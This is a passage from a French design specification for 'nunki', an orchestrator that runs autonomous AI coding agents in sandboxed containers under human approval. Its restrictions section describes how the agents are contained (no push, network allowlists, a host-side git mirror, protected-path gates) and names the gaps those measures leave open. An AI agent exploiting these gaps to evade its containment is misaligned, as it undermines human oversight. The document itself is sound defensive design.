# nunki — spécification

> **Statut : v2.** Cette spécification a été passée par deux revues
> indépendantes, dont les corrections sont intégrées.
>
> Périmètre : **un orchestrateur de missions par IA, et rien d'autre.** Pas de
> génération de projet, pas de scaffolding.
>
> L'ordre des sections est celui de la décision : le but, qui fait quoi, les
> restrictions, et seulement ensuite le mécanisme. Un lecteur qui s'arrête à la
> section 3 doit pouvoir dire si le système fait ce qu'il faut ; la section 4 ne
> fait que dire comment. La section 7 dit ce que tout ça coûte.

## 1. Le but

`nunki` fait travailler des agents de code **seuls, longtemps et en parallèle**
sur un dépôt, sous la supervision d'un poste de commandement (le HQ) tenu par
un humain et sa session d'assistant, sans que l'humain soit dans la boucle
d'exécution et sans qu'il cesse d'être le point de contrôle.

Il est **agnostique à la stack** : Rust, Python, TypeScript, Go ou autre ne
changent que des fragments déclarés (batterie, caches, domaines, fichiers
verrouillés), jamais le cœur.

Il est **agnostique au harnais** : Claude Code aujourd'hui, OpenCode, Codex ou
un autre demain. Le harnais est un exécutant interchangeable ; rien de ce qui
fait la méthode ne vit dans ses fichiers propres.

Ce qui fait la méthode : le HQ comme lieu de décision ; une mission autoportante (cadre, journal,
livrable, canal de suivi) qui survit à la perte de contexte ; des portes de
vérification déterministes ; des slots isolés ; un seul geste humain non
délégable, la validation du push, et le merge ; et trois agents aux rôles
distincts — codeur, intégrateur, sécurité.

Ce qui est abandonné, et pourquoi : l'installeur qui copie des fichiers dans
le dépôt cible et passe ensuite sa vie à décider à qui ils appartiennent
(manifeste, checksums, `.new`, fusions dans les fichiers de réglages). Chaque
règle de propriété était un endroit où détruire du travail en silence.

**Ce que `nunki` est, en un mot : un orchestrateur de missions par IA sur un
dépôt existant.** Ce n'est **pas** un
générateur de projets : `nunki` ne crée pas de dépôt, ne choisit pas de
structure, ne pose pas de squelette applicatif. Un dépôt vide qu'on veut
amorcer est un dépôt existant comme un autre, et l'amorçage est une mission
parmi d'autres, cadrée par un humain.

## 2. Qui fait quoi

Cinq rôles. Chacun a une seule source de vérité, et un rôle n'écrit jamais
dans celle d'un autre.

| rôle | où il tourne | ce qu'il fait | ce qu'il ne fait jamais | source de vérité |
|---|---|---|---|---|
| **l'humain** | sa machine | valide le cadre d'une mission, arbitre ce qui sort du cadre, **valide le push** une fois les trois rôles verts, merge sur la forge | exécuter | — |
| **le HQ** (superviseur) | une session d'assistant interactive, sur la machine de l'humain — ou, à son choix, dans le seul conteneur interactif du système, qui monte alors le socket du moteur : c'est accepté parce qu'aucun agent n'y tourne, et c'est la seule exception à 3.2 | cadre les missions, les surveille, lance leur vérification, tient le journal et le tableau de bord, rejoue les preuves dans le conteneur du slot (`nunki exec`), **pousse la branche après la validation humaine** | coder dans une mission, pousser avant la validation, merger | son journal, `~/.nunki/<projet>/` |
| **l'agent codeur** | le profil **mission** du slot : aucun service externe | exécute la mission par runs, commite ce qu'elle prescrit, tient le journal de mission et le livrable ; écrit les **tests unitaires et d'intégration** (plusieurs unités ensemble, dépendances bouchonnées ou composant local jetable) | pousser, poser une question bloquante, sortir du périmètre | `MISSION.md` pour le cadre, `JOURNAL.md` pour l'état |
| **l'agent intégrateur** | le profil **système** du même slot : pare-feu élargi aux services déclarés, identifiants de test montés, services levés par `nunki` à côté de lui | **connecte le livrable aux infrastructures externes** — bases de données, API tierces, files de messages, services — joue migrations et fixtures, écrit et **lance les tests système** : bout en bout sur services réels, et tests de contrat contre les API tierces ; commite ce câblage et ces tests ; rend `INTEGRATED` ou `BROKEN` | pousser, toucher au code métier au-delà du câblage (défini en 4.4), lever lui-même un conteneur | `MISSION.md` d'intégration, `JOURNAL.md`, les runs système |
| **l'agent sécurité** | le profil **système** du même slot s'il y a des services, sinon le profil mission ; le code monté en lecture seule, un dossier de mission en écriture | attaque le livrable **intégré** : secrets exposés, entrées non validées, dépendances à avis, surface réseau, chemins protégés touchés, fuzz des entrées, et les points d'intégration que l'intégrateur vient d'ouvrir ; rend un rapport et un verdict `CLEAR` ou `FINDINGS` | corriger, commiter, pousser | le livrable intégré, la configuration, les dépendances |

Le codeur voit les services : non. L'intégrateur et la sécurité les voient :
oui, les mêmes, avec les mêmes identifiants de test. Une sécurité « sans
service externe » attaquerait une application qui ne démarre pas, et rendrait `CLEAR` sur un
binaire qui n'a rien fait. On ne pentest pas un système qui n'est pas
branché ; la sécurité hérite du profil système, et son fuzz d'API vise le
livrable qui tourne.

La relecture commit par commit, le périmètre et les preuves ne sont pas un rôle : ce sont des
**instruments du HQ**, tenus par les portes de vérification (4.4) et par des
relecteurs que le HQ lance à la demande, sans droits d'écriture.

Deux règles traversent le tableau.

- **Le rapport d'un agent n'est jamais la vérité, le livrable l'est.** Le HQ
  relit le code et rejoue les preuves ; un relecteur peut se tromper de
  scénario tout en ayant raison sur la structure.
- **Un agent ne corrige jamais son propre constat.** Il le rapporte tel quel.
  C'est le HQ qui décide de la suite, et sa suite est la boucle d'itération de
  4.5 — automatique et bornée. Les deux ne se contredisent pas : l'agent
  rapporte, le HQ itère.

**Qui appelle qui, et quand : la forme de la mission est déclarée au
cadrage.** Le HQ enchaîne les rôles toujours dans
le même ordre, mais **une mission qui n'a pas de services n'appelle pas
l'intégrateur, et une mission sans surface exposée n'appelle pas l'agent
sécurité** : les forcer donnerait un `INTEGRATED` ou un `CLEAR` qui n'a rien
vérifié, le vert creux que ce projet refuse. La sécurité reste systématique
sous sa forme **mécanique** — audit des dépendances, scan de secrets, analyse
statique par stack — jouée comme portes du HQ sur chaque mission, sans agent.

L'en-tête de `MISSION.md`, validé par l'humain avant le lancement, déclare :

| champ | valeurs | ce qui en découle |
|---|---|---|
| `integration` | `none` (avec la raison en une ligne), ou la liste des services | avec `none`, pas de mission d'intégration ; sinon le profil système et l'intégrateur |
| `security` | `gates` ou `agent` | `gates` : les portes mécaniques seulement ; `agent` : en plus, la mission de sécurité — dans le profil système s'il y a des services, sinon dans le profil mission, sur le livrable seul |
| `rigor` | `prototype`, `standard` ou `critical` (absent : `critical`) | le niveau d'exigence : ce que demande la porte 7 (4.4) et combien de tours de sécurité sont joués (4.5). Un `prototype` est la forme **code seul** par construction : `mission new`, le démarrage et le recadrage refusent des services ou l'agent sécurité à côté de lui |

`security: agent` s'impose dès que la mission a des services, une surface
exposée (HTTP, fichier importé, message reçu), de l'authentification, de la
cryptographie, ou un parseur d'entrée non fiable. `nunki.yaml` nomme des
**chemins qui interdisent de sous-déclarer** : un commit sous `migrations/`,
`api/`, `auth/` — ce que le projet liste — rend rouge, à la porte de
périmètre, une mission déclarée `integration: none` ou `security: gates`,
avec le message qui dit pourquoi. Le HQ propose la forme, l'humain la valide,
la liste empêche la facilité.

Trois formes en pratique : **code seul** (codeur, portes dont la sécurité
mécanique) ; **code plus agent sécurité** (idem, puis la sécurité sur le
livrable, sans services) ; **code plus intégration plus sécurité** (le flux
complet). Le fuzz de bibliothèque et les invariants ne dépendent pas de la
forme : prescrits au cadrage, ils sont joués par le codeur sur toute fonction
qui prend une entrée, domaine pur compris — c'est là qu'ils rendent le plus.
Le flux complet et les règles d'itération sont en 4.5.

**L'intégrateur et la sécurité travaillent en missions**, comme le codeur :
un dossier, un `MISSION.md`, un journal, un verdict. L'intégrateur produit du
code (câblage, configuration, tests système) et commite, donc il a besoin de
tout ce qu'une mission donne — branche, runs, reprise à froid. La sécurité ne
commite pas mais laisse un rapport qui doit être rejouable, et un journal de
mission est la forme la plus simple de cette trace.

**L'intégrateur travaille sur la branche du codeur.** La pull request porte le code et son intégration ensemble, et
c'est l'ensemble qui est relu, poussé et mergé.

**Deux niveaux de test, deux profils.** Avec les mots de l'échelle classique pour qu'un agent les comprenne du premier coup.

| niveau | ce qu'il vérifie | l'extérieur | qui | où |
|---|---|---|---|---|
| **unitaire + intégration** | une unité seule ; plusieurs unités ensemble (service et dépôt de données, handler et routeur) | bouchonné, ou un composant local jetable — un **processus dans l'image** (SQLite, un PostgreSQL embarqué, un Redis local), déclaré par le Dockerfile de stack, jamais un conteneur levé par le test | le codeur | le profil mission, sans réseau vers les services |
| **système** (bout en bout, et contrat contre les API tierces) | l'application assemblée, branchée sur ses **vraies** dépendances | réel, dans un environnement de test | l'intégrateur | le profil système, avec la liste blanche et les identifiants de test que la mission déclare |

Un test qui bouchonne l'extérieur est un test d'intégration, quel que soit
son nom, et il est au codeur. Un mock dans un test système n'est admis que
quand le service réel est inaccessible, et le journal dit lequel et pourquoi.

**Où vivent les services externes** du profil système : trois cas, déclarés
dans le bloc structuré du `MISSION.md` d'intégration (4.1), et c'est la
déclaration qui décide de la liste blanche réseau et des identifiants montés.
**Seul `nunki` lève des conteneurs**, depuis l'hôte ; l'intégrateur rejoint ce
qui est là. Des services « lancés par lui » imposeraient le socket Docker dans
le conteneur, c'est-à-dire root sur la machine.

| les services sont | l'intégrateur | réseau | identifiants |
|---|---|---|---|
| **en Docker**, levés par `nunki` à côté de l'agent (le fichier de services du projet), ou par l'humain sur un réseau nommé | les rejoint, joue migrations et fixtures | le réseau nommé du profil, rien d'autre | ceux du fichier de services, jetables |
| **en Kubernetes** | les atteint par un accès dédié au cluster de test | les adresses du cluster déclarées | un compte de service de test, portée minimale |
| **hors de la machine** — une vraie API, un vrai fournisseur | les appelle pour de vrai | les domaines déclarés, un par un | un identifiant de **palier de test** du fournisseur ; s'il n'en a pas, c'est un arbitrage humain écrit dans `MISSION.md`, et 3.2 dit ce que ça expose |
| **inaccessibles** | pose un mock, le nomme au journal avec la raison | — | — |

**Fuzz, invariants, mutants : trois rôles, pas quatre.** Trois techniques, trois natures, chacune chez celui qui a déjà
le bon point de vue et la bonne indépendance : le HQ juge les tests du codeur
sans les avoir écrits, la sécurité attaque un code qu'elle n'a pas écrit, le
codeur prouve des propriétés qu'il n'a pas choisies.

- Les **invariants** (tests par propriétés) décrivent le contrat du code ; ils
  s'écrivent avec lui. Ils sont au **codeur**, prescrits comme preuves dans
  `MISSION.md` (« une preuve incapable d'échouer ne prouve rien »).
- Le **fuzzing** a deux formes dans la pratique, et elles ne vont pas au même
  rôle. Le fuzz **de bibliothèque** (cargo-fuzz, libFuzzer, le fuzz natif de
  Go) vise des fonctions isolées — parseurs, décodeurs — et se joue sans
  service, en campagne courte : il est au **codeur**, dans son commit stage.
  Le fuzz **d'API ou de protocole** vise un système qui tourne ; c'est un outil
  de pentest, il est à l'agent **sécurité**, sur le livrable intégré — et
  **jamais contre un fournisseur tiers réel**, dont les conditions
  d'utilisation l'interdisent en général : le fuzz vise le livrable, pas ce
  qu'il appelle.
- La **mutation** ne teste pas le code, elle teste les **tests**. C'est une
  **porte du HQ** (4.4, porte 7), jouée sur ce que la branche a changé avant de
  lancer l'intégrateur ; un mutant survivant revient au codeur avec ses trois
  issues possibles (tué par un test nommé, démontré équivalent en une phrase,
  reconnu comme bug et figé dans un test rouge). Le HQ décide et lit ; la
  campagne **s'exécute dans le conteneur du slot**, où sont la toolchain, le
  cache et l'isolation — jamais sur la machine de l'humain, qui n'a pas à
  savoir compiler la stack.

Ce qui vaut pour la mutation vaut pour le fuzz : l'agent qui a le bon point de
vue décide, la charge tourne dans un conteneur autonome.

**Le pipeline, dans l'ordre, inspiré des cadres écrits — et là où il s'en
écarte.** Les attributions sont vérifiées sur les textes intégraux. Les
niveaux de test sont ceux d'ISTQB v4 et d'ISO/IEC/IEEE 29119, fusionnés deux
par deux (composant et intégration de composants ; intégration de systèmes
et système), et le mot « acceptation » du tableau est celui de Humble et
Farley, pas le niveau ISTQB du même nom, qui est humain. L'ordre des étapes
est celui du pipeline de livraison continue de Humble et Farley — commit
stage, acceptation automatisée, release — avec **un écart assumé** : leur
étape d'acceptation bouchonne les systèmes tiers, et `nunki` y branche les
services réels et les API tierces, parce que c'est ce que l'intégrateur est
fait pour vérifier. La place de la sécurité mécanique au commit stage suit
NIST SSDF (PW.8) et OWASP SAMM, qui demandent des tests de sécurité
automatisés tout au long du pipeline ; l'agent sécurité sur le livrable
intégré est un choix de `nunki`, que ces cadres n'imposent pas. La mutation à la
revue, sur les lignes changées, vient de Google (Petrović et Ivanković,
2018), **mais Google n'en fait ni une porte ni un score** : les survivants y
sont des constats présentés au relecteur, et c'est cette forme que la porte
7 reprend, sans seuil.

| étape | qui | contenu | pourquoi là |
|---|---|---|---|
| **commit stage** | le codeur | code ; tests unitaires et d'intégration étroite ; tests par propriétés prescrits ; lint ; analyse statique et audit de dépendances par stack ; fuzz de bibliothèque en campagne courte | tout ce qui tourne sans service, en minutes. **Ce qui parle à un service extérieur est bouchonné, jamais ignoré** — la ligne « unitaire + intégration » ci-dessus le dit, et le **prompt du codeur** le dit aussi. Il écrit contre une couture à lui — un trait, une fonction, une interface — et prouve tout ce qui entoure l'appel : la requête construite, les lignes converties, ce que veut dire une réponse vide. L'appel lui-même est à l'intégrateur, contre le service. Un `#[ignore]` est au test système de l'intégrateur et à rien d'autre. Un agent à qui rien ne dit la règle écrit un store de base de données sans couture ; la campagne de mutation rend alors **des survivants que personne dans son conteneur ne peut tuer**, et la porte 7 mange ses trois tentatives sur un triage imprenable. Une porte qui exige ce que rien n'énonce note l'agent sur un secret |
| **mutation** sur ce que la branche a changé | porte du HQ | campagne dans le conteneur du slot, chaque survivant trié par le codeur | ne dépend que du code et des tests unitaires ; jouée plus tard, elle renverrait au codeur après avoir payé l'intégration et la sécurité pour rien |
| **acceptation** | l'intégrateur | tests système de bout en bout sur services réels ; tests de contrat contre les API tierces ; cas d'erreur d'intégration écrits à la main (connexion refusée, 500, délai) | l'étape d'acceptation automatisée, sur un environnement proche de la production |
| **sécurité dynamique** | la sécurité | analyse dynamique, fuzz d'API, pentest, sur le livrable intégré | les cadres la placent toujours sur un système déployé |
| **release** | l'humain | validation, push, merge | le seul geste non délégable |

Chaque étape ne se lance que si la précédente est verte, et plus on avance,
plus c'est lent et cher — c'est la raison de l'ordre, pas une préférence.

**Ce que l'intégrateur écrit, et pourquoi il commite.** Dans l'étape d'acceptation, quelqu'un doit écrire les tests
système, et le codeur ne le peut pas sérieusement : il n'a pas les services
pour les faire tourner, il les écrirait à l'aveugle. L'intégrateur écrit donc
les tests de bout en bout et de contrat, la configuration qui pointe vers
les services de test, les jeux de données et fixtures, l'ordre de jeu des
migrations — c'est ce que la spec appelle le **câblage**, et la porte 4 en
tient la liste. Il commite parce que ces fichiers font partie du livrable :
sans eux dans la branche, la CI ne rejoue pas les tests système et la pull
request ne porte que la moitié du travail.

Le quatrième rôle reste une option, avec un critère mesurable pour l'ouvrir :
si la sécurité ou l'intégrateur trouvent régulièrement des défauts que des
tests unitaires auraient dû attraper, ou si le taux de mutants survivants
reste haut malgré la porte, c'est le signal qu'il faut un adversaire dédié.
Sans ce signal, la répartition suffit.

## 3. Les restrictions

Elles sont ce qui rend l'autonomie acceptable. Elles se lisent comme des
invariants : si l'un tombe, le système n'est plus sûr, quel que soit le reste.

### 3.1 Ce qu'un agent ne peut jamais faire

1. **Pousser.** Le push n'a lieu qu'après validation humaine, et le merge est
   humain. Tout le reste peut être autonome parce que ceux-là ne le sont pas.
2. **Écrire sur une branche protégée.** `main`, `dev`, et ce que le dépôt
   déclare.
3. **Lire ou écrire un secret de production.** Fichiers d'environnement,
   clés, certificats : aucun n'est présent dans un conteneur d'agent. Ce
   qu'un agent voit, ce sont des **identifiants de test**, et 3.2 dit
   honnêtement ce que ça vaut.
4. **Éditer un chemin protégé** déclaré par le projet : CI, fichiers vendorés,
   témoins de test, fichiers déjà présents sur la base sous un dossier de
   migrations. Créer un fichier neuf dans ces zones peut rester libre
   (« réécrire est l'accident, créer est le travail »).
5. **Atteindre le dépôt principal.** Un agent ne travaille que dans son slot ;
   ses commits n'en sortent que quand le HQ vient les chercher.
6. **Sortir du réseau autorisé.** Liste blanche par rôle, par stack et par
   mission, **vide par défaut**, tout le reste refusé et journalisé.
7. **Poser une question bloquante.** Une décision imprévue se prend dans le
   sens le plus conservateur, se consigne comme `ARBITRAGE-PROVISOIRE`, et se
   présente dans le journal à la fin du run.
8. **Faire exécuter quoi que ce soit à l'hôte par le `.git` de son slot.**
   Configuration, hooks, attributs, sous-modules, refs de remplacement,
   greffes, alternates : rien de ce que l'agent écrit dans le `.git` ou
   l'arbre de son slot n'est exécuté ni cru par un git que `nunki` lance sur
   l'hôte.

### 3.2 Comment ces restrictions sont tenues — la règle d'agnosticité

**Une restriction ne repose jamais sur le harnais.** Les trois harnais visés
ont aujourd'hui un mécanisme de garde — hooks pour Claude Code, hooks pour
Codex depuis sa version 0.117, plugins pour OpenCode — mais aucun n'a la
même forme, aucun n'est garanti sur le suivant, et un harnais que `nunki`
n'a pas encore rencontré n'en a peut-être pas. Ce qui fait respecter la
section 3.1 doit exister quel que soit l'exécutant :

| restriction | tenue par | ce que ça ne tient pas, dit honnêtement |
|---|---|---|
| pousser, atteindre le dépôt principal | le slot : un clone dont l'`origin` est un chemin hôte inexistant dans le conteneur, cloné **sans liens durs** (`--no-hardlinks` : un clone local à liens durs partage ses objets `.git` avec le dépôt principal, et qu'une écriture brute dans le conteneur les corrompt) ; **aucun credential de forge** dans un conteneur, et **aucun domaine de forge** dans la liste blanche du codeur | un identifiant de forge qui arriverait par une autre voie — un fichier oublié dans le dépôt, une API tierce à intégrer qui *est* une forge — donne à l'agent le droit de pousser n'importe où : ces cas sont un arbitrage humain écrit, jamais un défaut |
| branche protégée | la forge (branches protégées) et la CI ; la porte 2 à chaque run ; la session HQ ne pousse que ce que les portes ont vu | localement, rien n'empêche un agent de commiter sur `main` dans son clone ; la porte 2 le voit, et la forge refuse le push. `nunki check` **vérifie la protection côté forge** par son API, avec le jeton du projet (`~/.nunki/<id>/forge-token`) ; sans lui, la ligne du jeton est rouge, même sous `forge_protection: by_hand` — c'est un prérequis du push —, et chaque branche est dite non vérifiée ; une branche que la forge dit non protégée est rouge. **Sauf si `nunki.yaml` déclare `forge_protection: by_hand`** : la forge ne peut pas tenir la règle et l'humain la tient lui-même ; `nunki check` ne demande alors rien à la forge et nomme chaque branche « tenue à la main », jamais verte — `nunki` ne voit pas un humain tenir une règle — ni rouge, car un rouge qu'on ne peut pas corriger apprend à ignorer le rouge. Ce que la forge aurait arrêté et que plus rien n'arrête alors : une session sur l'hôte qui tient les credentials git de l'humain ; un agent en conteneur n'a de toute façon ni credential ni domaine de forge (ligne précédente). Sur un dépôt privé de l'offre gratuite de GitHub, la protection ne peut être ni posée ni lue (403 « Upgrade to GitHub Pro ») — c'est le cas typique de `by_hand` ; le champ `protected` de la branche reste lisible, et c'est lui que `nunki check` lit. Un 404 n'est lu comme « branche absente » que si GitHub répond « Branch not found » : le même code répond à un jeton qui ne voit pas le dépôt, et celui-là est « non vérifié », jamais vert ni rouge |
| secrets | rien n'est monté dans un profil mission ; dans un profil système, seuls des fichiers d'identifiants **nommés par la mission** et **rangés dans un dossier réservé aux identifiants de test** (4.1) sont montables, en lecture seule ; un utilisateur sans droits dans le conteneur | **l'agent lit ce que l'application lit** : même utilisateur, même processus. Un identifiant de test monté est visible de l'agent, et le jeton du harnais est dans son environnement. C'est assumé : la garantie ne porte pas sur « l'agent ne lit pas », qu'aucun mécanisme agnostique ne tient, mais sur « rien de production n'entre dans un conteneur », que le dossier réservé rend mécanique ; un hook de harnais peut refuser la lecture plus tôt, en confort |
| chemins protégés | la porte de périmètre, **par commit et à la fin de chaque run** (4.4), sur le diff base..HEAD ; la relecture du HQ | entre deux runs, un commit interdit existe déjà dans le clone ; il est refusé au run suivant, pas à l'écriture. Un hook de harnais peut refuser plus tôt (confort, 4.3) |
| réseau | le **pare-feu du conteneur** (4.1 bis) : un **sidecar** qui possède l'espace réseau et détient seul les capacités, l'agent qui le rejoint sans aucune ; règles non posées = agent qui ne démarre pas ; le port 53 détourné vers un résolveur **filtrant** qui ne relaie jamais ; aucune plage privée ouverte ; liste blanche par rôle | rien ici ne protège du contenu qu'un domaine autorisé sert. Les adresses suivent les réponses DNS, donc un CDN qui bouge reste joignable ; `nunki check` sonde de l'intérieur |
| exécuter du code sur l'hôte par la configuration git du slot | aucun git de `nunki` ne tourne dans un slot : un **miroir** à côté du slot, hors de tout montage, écrit par l'hôte seul, reçoit ses commits par un fetch qui hache chaque objet ; ses refs sont lues dans leurs fichiers, avec une borne de taille ; configuration système et globale coupées, aucune variable `GIT_*` héritée, objets de remplacement ignorés. Aucun git n'est lancé dans l'arbre du slot : un gitlink est refusé et la descente dans les sous-modules coupée ; un slot dont le magasin d'objets nomme des alternates, ou porte autre chose que des fichiers et des répertoires ordinaires, est refusé avant d'être lu | un humain qui lance `nunki` depuis l'intérieur d'un slot y lance `git rev-parse`, qui lit sans exécuter. Un fichier spécial (une FIFO) dans un dépôt imbriqué non suivi peut bloquer la porte 1 : c'est la disponibilité, pas l'exécution |
| démarrer un conteneur avec le pouvoir du moteur par le fichier de services du projet | le fichier est à l'humain : il est lu au commit d'où part la branche de la mission, par le miroir, jamais dans l'arbre ni dans les commits de la branche, et la porte 4 refuse tout commit d'agent qui le touche ; il est relu dans un **modèle fermé** dont `nunki` émet son propre rendu (aucune clé hors modèle, aucune interpolation, aucune fonctionnalité YAML qui porte un sens au-delà du parseur) ; un profil ne lève ce rendu que si un humain en a approuvé l'empreinte (`nunki services --approve`, conservée dans `hq/services.json`, jamais monté) ; les services sont clôturés par `nunki` (4.1 bis) | un humain qui approuve sans lire le rendu ; un humain malveillant qui écrit dans le HQ |
| configurer le harnais d'un autre rôle ou d'une autre mission | le harnais démarre hors de l'arbre, dans un répertoire en lecture seule qui ne porte que le lien vers `AGENTS.md` ; son état, les caches et les répertoires d'écriture de la sécurité sont des volumes par cadrage de mission et par rôle | du code de l'arbre exécuté dans le conteneur d'un rôle — un `build.rs`, un test, le script de lancement — peut encore écrire l'état du harnais **de ce rôle** pendant son run ; il se voit dans le diff, et seule la séparation du harnais et du code qu'il exécute le fermerait |
| qu'un rôle transmette au suivant ce qui n'est pas dans son commit | l'arbre est passé à son commit et son répertoire git reconstruit depuis le miroir à chaque changement de rôle et au démarrage d'une mission ; l'état du harnais et les caches sont par cadrage de mission et par rôle | le code du commit lui-même — un `build.rs`, un test, le script de lancement — s'exécute dans le conteneur du rôle suivant ; il est dans le diff, et seule la séparation du harnais et du code qu'il exécute le fermerait. La copie propre de `HEAD` et ses caches vivent dans le conteneur de preuve, qu'aucun agent n'atteint, et sont par cadrage de mission (4.1) : ce que le code du commit laisse dans un cache gardé n'est relu que par les preuves de la même mission |
| question bloquante | le mode sans interface (4.3) : ce qui aurait demandé est refusé ; le contrat de run et le journal | — |

Un hook, un plugin ou un réglage de harnais peut **doubler** une de ces lignes
pour refuser plus tôt et plus lisiblement. C'est un confort par harnais,
livré comme un adaptateur, jamais la garde.

Corollaire, hérité et vérifié : **en autonome, refuser est sûr et demander est
dangereux.** Un refus est lu par l'agent comme une erreur d'outil et il
enchaîne ; une question attend quelqu'un qui n'est pas là.

Ce corollaire porte sur la **question**, pas sur le refus systématique. Ce
qui rend une question impossible est `--permission-prompts none`, passé quel
que soit le mode ; ce que le mode choisit, c'est qui décide à la place de
l'humain. Le projet le déclare (`permission_mode:` dans `nunki.yaml`, `auto` par
défaut — voir le tableau des harnais en 4.3), parce que
tout refuser est aussi une manière de finir un run sans rien avoir produit.

En mode `auto`, c'est un classifieur qui décide à la place du propriétaire,
et il juge une action d'après ce que le run s'est vu demander. Le message du
run le dit donc : le propriétaire demande au codeur et à l'intégrateur de
committer leur travail sur la branche de la mission, et jamais de pousser ;
à l'agent de sécurité, il dit qu'il ne committe rien. L'adaptateur Claude
Code passe la même chose à l'invocation, dans ses réglages (3.3, point 1).
C'est un confort pour un harnais, pas une garde : le conteneur et les
portes restent l'application de la règle.

### 3.3 Ce que `nunki` ne fait jamais dans un dépôt

1. Il n'écrit pas dans les fichiers de réglages d'un harnais (`settings.json`
   et consorts). Il les lit s'il le faut. Ce qu'un adaptateur doit passer au
   harnais, il le passe **à l'invocation** (Claude Code accepte ses réglages
   en argument de `-p`), jamais en écrivant dans le slot.
2. Il ne supprime jamais un fichier qu'il n'a pas créé — et un slot, qu'il a
   créé, n'est pas supprimé ni remis à zéro tant qu'il porte des commits non
   rapatriés : `nunki slot rm` et `reset` refusent, et nomment la branche.
   Archiver une mission ne supprime rien, ses volumes compris : `nunki slot
   reset` les retire, pour toutes les missions du slot, et `nunki slot rm`
   ne les retire pas.
3. Il n'écrase jamais un fichier qu'un humain est censé éditer. S'il a une
   version nouvelle à proposer, il la dépose à côté.
4. Il ne décide pas du `.gitignore` du projet. Il peut poser un
   `.gitattributes` **absent** pour forcer LF (4.2 bis), et le dépose à côté
   s'il en existe un.
5. Il ne commite jamais, et ne pousse que par `nunki push`, sur l'ordre
   explicite de l'humain.

### 3.4 Ce qui ne doit pas entrer dans le commun

Pour que le socle reste commun à des gens qui travaillent différemment :
pas de commit automatique, pas de rituel de session obligatoire, pas de porte
propre à un type de projet, et pas d'écriture hors des quatre lieux qui sont
au système — le dépôt cible (où ne vont que `AGENTS.md`, son import et un
`.gitattributes` absent), le home du projet (`~/.nunki/<projet>/` : sa
configuration, son HQ, ses fragments de stack), les slots à côté du dépôt, et
les volumes nommés du moteur de conteneurs.

## 4. Le mécanisme

Tout ce qui précède se tient avec trois couches. Chacune a une frontière
nette, et seule la troisième connaît le harnais.

### 4.1 Le socle portable — des fichiers

Ce que tout harnais lit ou que `nunki` lit lui-même. Du Markdown, du shell, du
YAML, du JSON, du git. Rien d'autre.

**Le YAML, `nunki` le lit par un seul lecteur et l'écrit par un seul
écrivain.** Tout fichier YAML qu'il lit — `nunki.yaml`, l'en-tête de mission,
l'index des comptes, `me.yaml`, un profil généré, un fichier de services —
passe par les mêmes réglages : une clé en double est une erreur, seuls `true`
et `false` sont des booléens (`restart: no` reste la chaîne `no`), une clé de
fusion `<<` est une clé ordinaire, jamais développée, et **une balise refuse
le fichier**, quelle qu'elle soit, avec sa ligne — `nunki` n'en écrit aucune,
et c'est là que deux analyseurs lisent le même texte en deux valeurs. Un
scalaire nu que l'analyseur lit comme un nombre (`012`, `1_000`) est un
nombre : un nom ou une chaîne écrit ainsi est refusé tant qu'il n'est pas
entre guillemets, et là où un nombre est attendu c'est ce nombre
(`retries: 1_000` vaut 1000). Une erreur de lecture nomme le fichier, la ligne
et la colonne, et ne recopie aucune ligne du fichier : un profil porte un
jeton. Et toute chaîne que `nunki` écrit en YAML — le fichier Compose généré,
l'en-tête de mission — est un scalaire entre guillemets, sur une ligne ; un
booléen, un nombre et `null` restent nus. Ce qu'il écrit est ainsi relu tel
qu'écrit par n'importe quel lecteur, Compose compris. Une règle de lint refuse
dans le code tout autre appel au lecteur, à l'écrivain ou à l'analyseur de la
bibliothèque.

| élément | forme | lu par |
|---|---|---|
| les règles du lieu | `AGENTS.md` à la racine (et par zone), **au projet** : il porte les règles du projet, et rien de `nunki`. Ce que `nunki` exige de ses agents — le contrat de run, ce qui leur est interdit, les branches et les chemins que le projet protège, son fichier de services — voyage dans le **prompt de rôle** (4.3), donné à chaque run quel que soit le harnais (Claude Code le reçoit par `--append-system-prompt-file`), qui leur dit aussi de lire `AGENTS.md` : un projet qui garde le sien n'en perd rien, et l'agent n'a pas à lire `nunki.yaml`, qu'aucun conteneur ne monte. Le harnais d'un agent démarre hors de l'arbre (4.3), où `nunki` lie l'`AGENTS.md` de l'arbre : Claude Code le lit là (depuis sa version 2.1.277, à travers le lien, mesuré sur 2.1.331), et aucun `CLAUDE.md` de l'arbre ne le précède ni n'est lu. `nunki init` écrit encore un `CLAUDE.md` absent comme ce seul import, pour un Claude Code qu'un humain lance dans le dépôt. **`nunki check` est rouge** si l'adaptateur ne mène pas le harnais à `AGENTS.md`, et **orange** pour un `CLAUDE.md` de l'arbre qui dit plus que l'import : ce qu'il dit de plus n'atteint aucun agent. Sans `AGENTS.md`, rien n'est rouge : le projet n'énonce pas de règles à lui. Un `AGENTS.md` qui contredit le prompt de rôle n'est pas arbitré par `nunki` : le conteneur et les portes tranchent, et ce qu'ils ne vérifient pas n'est qu'espéré | tous les harnais qui le supportent, Claude Code compris ; l'agent, sur l'ordre du prompt de rôle, qui lui dit aussi de lire l'`AGENTS.md` de chaque répertoire où il travaille |
| les compétences | `SKILL.md`, standard ouvert (agentskills.io) adopté par OpenCode, Codex, Gemini CLI, Cursor, Copilot et d'autres ; il peut porter des choses essentielles | les harnais |
| la mission | un dossier **au HQ, hors de l'arbre git** (voir les montages) : `MISSION.md`, `FOLLOWUP_HQ.md` et `MUTANTS.json` (à l'humain et au HQ, lecture seule pour l'agent), `JOURNAL.md`, `VERDICT.json` (à l'agent), `PR.md` (au codeur et à l'intégrateur ; en lecture seule pour l'agent sécurité), `MUTANTS.triage.json` (au codeur seul ; en lecture seule pour l'intégrateur et l'agent sécurité) — la même forme pour les trois rôles | l'agent qui la porte, le HQ |
| le bloc structuré de `MISSION.md` | un en-tête YAML que `nunki` lit, valide et **fige dans son état à la validation humaine** : forme (`integration`, `security`), rôle, branche, base, **la liste des lots** (un identifiant et un titre chacun — c'est elle qui donne « un run par lot » et qui fait refuser un `VERDICT.json` écrit avant que le dernier lot ait son entrée « fini » dans le journal), borne de volets, tentatives par lot, délais, script de lancement, **niveau d'exigence** (`rigor:`, pris de `--rigor`, sinon de `nunki.yaml`, sinon `critical`) et **seuil de mutation** (`mutation_threshold:`, figé depuis `nunki.yaml` avec lui ; un en-tête plus ancien qui ne le porte pas lit celui du projet), **modèle** (`model:`, quand le harnais en prend un ; `nunki.yaml` le déclare pour le projet et l'en-tête le raffine), et pour une mission d'intégration les **services** (réseau nommé, adresses, domaines, et `shared: true` pour un fournisseur réel, que les autres missions attendent — 7) et les **fichiers d'identifiants** montés. La prose du gabarit vient après, pour l'agent. L'agent ne peut pas l'écrire, et `nunki` ne le relit pas en cours de mission. L'état 